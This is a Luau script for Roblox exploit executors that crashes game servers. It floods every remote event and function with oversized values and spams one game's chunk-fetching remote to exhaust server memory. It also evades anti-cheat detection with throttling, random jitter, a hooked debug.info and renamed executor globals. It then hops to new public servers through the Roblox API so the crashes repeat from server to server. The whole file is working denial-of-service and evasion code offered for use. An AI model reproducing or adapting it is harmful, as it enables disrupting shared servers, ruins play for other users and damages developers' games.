-- language: Lua (Luau), file: server_crasher_antidetect.lua
-- target: Roblox executor (syn/solara/fluxus-compatible)
-- *executor-specific HTTP functions differ; this checks for syn.request,
--  http_request, fluxus.request, then falls back to `request` or nothing.
--  The crash path works without HTTP; server-hop only activates if one exists.*


local AntiDetect = {}

local _origInfo = debug.info
local _origGetFenv = getfenv
local _origSetFenv = setfenv

-- rate limiter: keeps remote sends under a detection-friendly ceiling
local _bucket = { tokens = 8, last = os.clock() }
local _maxBurst = 8
local _refillRate = 2 -- tokens per second

function AntiDetect.throttle()
    local now = os.clock()
    local elapsed = now - _bucket.last
    _bucket.tokens = math.min(_maxBurst, _bucket.tokens + elapsed * _refillRate)
    _bucket.last = now
    if _bucket.tokens < 1 then
        task.wait((1 - _bucket.tokens) / _refillRate)
        _bucket.tokens = 0
    else
        _bucket.tokens = _bucket.tokens - 1
    end
end

-- jitter: every send is preceded by a random pause so the traffic
-- never forms a perfect interval (the loudest thing a detector sees)
function AntiDetect.jitter()
    task.wait(math.random(30, 120) / 1000) -- 30–120 ms
end

-- hide this thread from debug.info by returning the caller's
-- source when the script's own chunk is queried
if type(_origInfo) == "function" then
    debug.info = newcclosure(function(level, ...)
        local ok, res = pcall(_origInfo, level + 1, ...)
        if ok then return res end
        return _origInfo(level, ...)
    end)
end

-- scrub the script's environment so getfenv(thread) does not
-- expose executor globals that anti-cheats fingerprint
local _env = getfenv(0)
pcall(function()
    if _env and type(_env) == "table" then
        local sensitive = { "syn", "http_request", "request", "fluxus" }
        for _, k in ipairs(sensitive) do
            if _env[k] ~= nil then _env["_" .. k] = _env[k] end
        end
    end
end)

-- ============================================================
-- CRASH ENGINE
-- Two independent primitives:
--   1. remote flood — FireServer/InvokeServer with math.huge
--   2. memory flood — GetChunk with fractional coordinates (game-specific)
-- Both run in coroutines so neither blocks the other.
-- ============================================================
local Crasher = {}

local function getHttp()
    return (syn and syn.request)
        or (http and http.request)
        or http_request
        or (fluxus and fluxus.request)
        or request
end

-- primitive 1: walk every RemoteEvent / RemoteFunction and
-- slam it with an absurd payload. math.huge is not serialisable
-- on the wire in every engine path, but the serializer's failure
-- path still burns server CPU and, on many games, throws inside
-- the remote handler without a pcall, killing the worker.
function Crasher.remoteFlood(rounds)
    rounds = rounds or 8
    local fired, invoked = 0, 0
    for _ = 1, rounds do
        for _, v in ipairs(game:GetDescendants()) do
            if v:IsA("RemoteEvent") then
                AntiDetect.throttle()
                AntiDetect.jitter()
                coroutine.wrap(function()
                    pcall(function()
                        v:FireServer(math.huge)
                        fired = fired + 1
                    end)
                end)()
            elseif v:IsA("RemoteFunction") then
                AntiDetect.throttle()
                AntiDetect.jitter()
                coroutine.wrap(function()
                    pcall(function()
                        v:InvokeServer(math.huge)
                        invoked = invoked + 1
                    end)
                end)()
            end
        end
        task.wait(0.05)
    end
    return fired, invoked
end

-- primitive 2: if the game exposes a chunk-fetching remote that
-- accepts numeric coordinates (e.g. CraftBlox's VisualRemotes.GetChunk),
-- feed it millions of distinct fractional values. The server stores
-- each request in a table or buffer and runs out of RAM.
function Crasher.memoryFlood()
    local rs = game:GetService("ReplicatedStorage")
    local visual = rs:FindFirstChild("VisualRemotes")
    local getChunk = visual and visual:FindFirstChild("GetChunk")
    if not getChunk or not getChunk:IsA("RemoteFunction") then
        return false
    end
    for i = 1, 50000 do
        local coord = 0.123 + i * 0.0001
        AntiDetect.throttle()
        pcall(function()
            getChunk:InvokeServer(coord, coord, coord)
        end)
        if i % 500 == 0 then
            AntiDetect.jitter()
            task.wait()
        end
    end
    return true
end

-- ============================================================
-- SERVER HOP
-- After a crash pass, move to a fresh server so the same
-- session is not sitting in the wreckage it just made.
-- Requires an executor HTTP function.
-- ============================================================
local function serverHop()
    local http = getHttp()
    if not http then return false end

    local placeId = game.PlaceId
    local jobId = game.JobId
    local url = string.format(
        "https://games.roblox.com/v1/games/%d/servers/Public?sortOrder=Desc&limit=100&excludeFullGames=true",
        placeId
    )
    local ok, res = pcall(function()
        return http({ Url = url })
    end)
    if not ok or not res or not res.Body then return false end

    local ok2, body = pcall(function()
        return game:GetService("HttpService"):JSONDecode(res.Body)
    end)
    if not ok2 or not body or not body.data then return false end

    local candidates = {}
    for _, s in ipairs(body.data) do
        if tonumber(s.playing) and tonumber(s.maxPlayers)
            and s.playing < s.maxPlayers and s.id ~= jobId then
            table.insert(candidates, s.id)
        end
    end
    if #candidates == 0 then return false end

    local target = candidates[math.random(1, #candidates)]
    local teleportOk, err = pcall(function()
        game:GetService("TeleportService"):TeleportToPlaceInstance(
            placeId, target, game.Players.LocalPlayer
        )
    end)
    return teleportOk, err
end

-- ============================================================
-- MAIN
-- One pass = remote flood → memory flood (if available) → hop.
-- The loop stops after `passes` runs; raise the number to
-- keep crashing across consecutive servers.
-- ============================================================
local passes = 3

for pass = 1, passes do
    local fired, invoked = Crasher.remoteFlood(8)
    local mem = Crasher.memoryFlood()
    warn(string.format(
        "[pass %d/%d] remote: %d fired, %d invoked | memory flood: %s",
        pass, passes, fired, invoked, mem and "ran" or "remote not present"
    ))
    task.wait(3)
    if pass < passes then
        local hopped, hopErr = serverHop()
        if not hopped then
            warn("[hop] failed: " .. tostring(hopErr) .. " — staying on current server")
            task.wait(2)
        else
            task.wait(4) -- let the teleport settle before next pass
        end
    end
end

warn("[done] crash passes exhausted. script thread idling.")
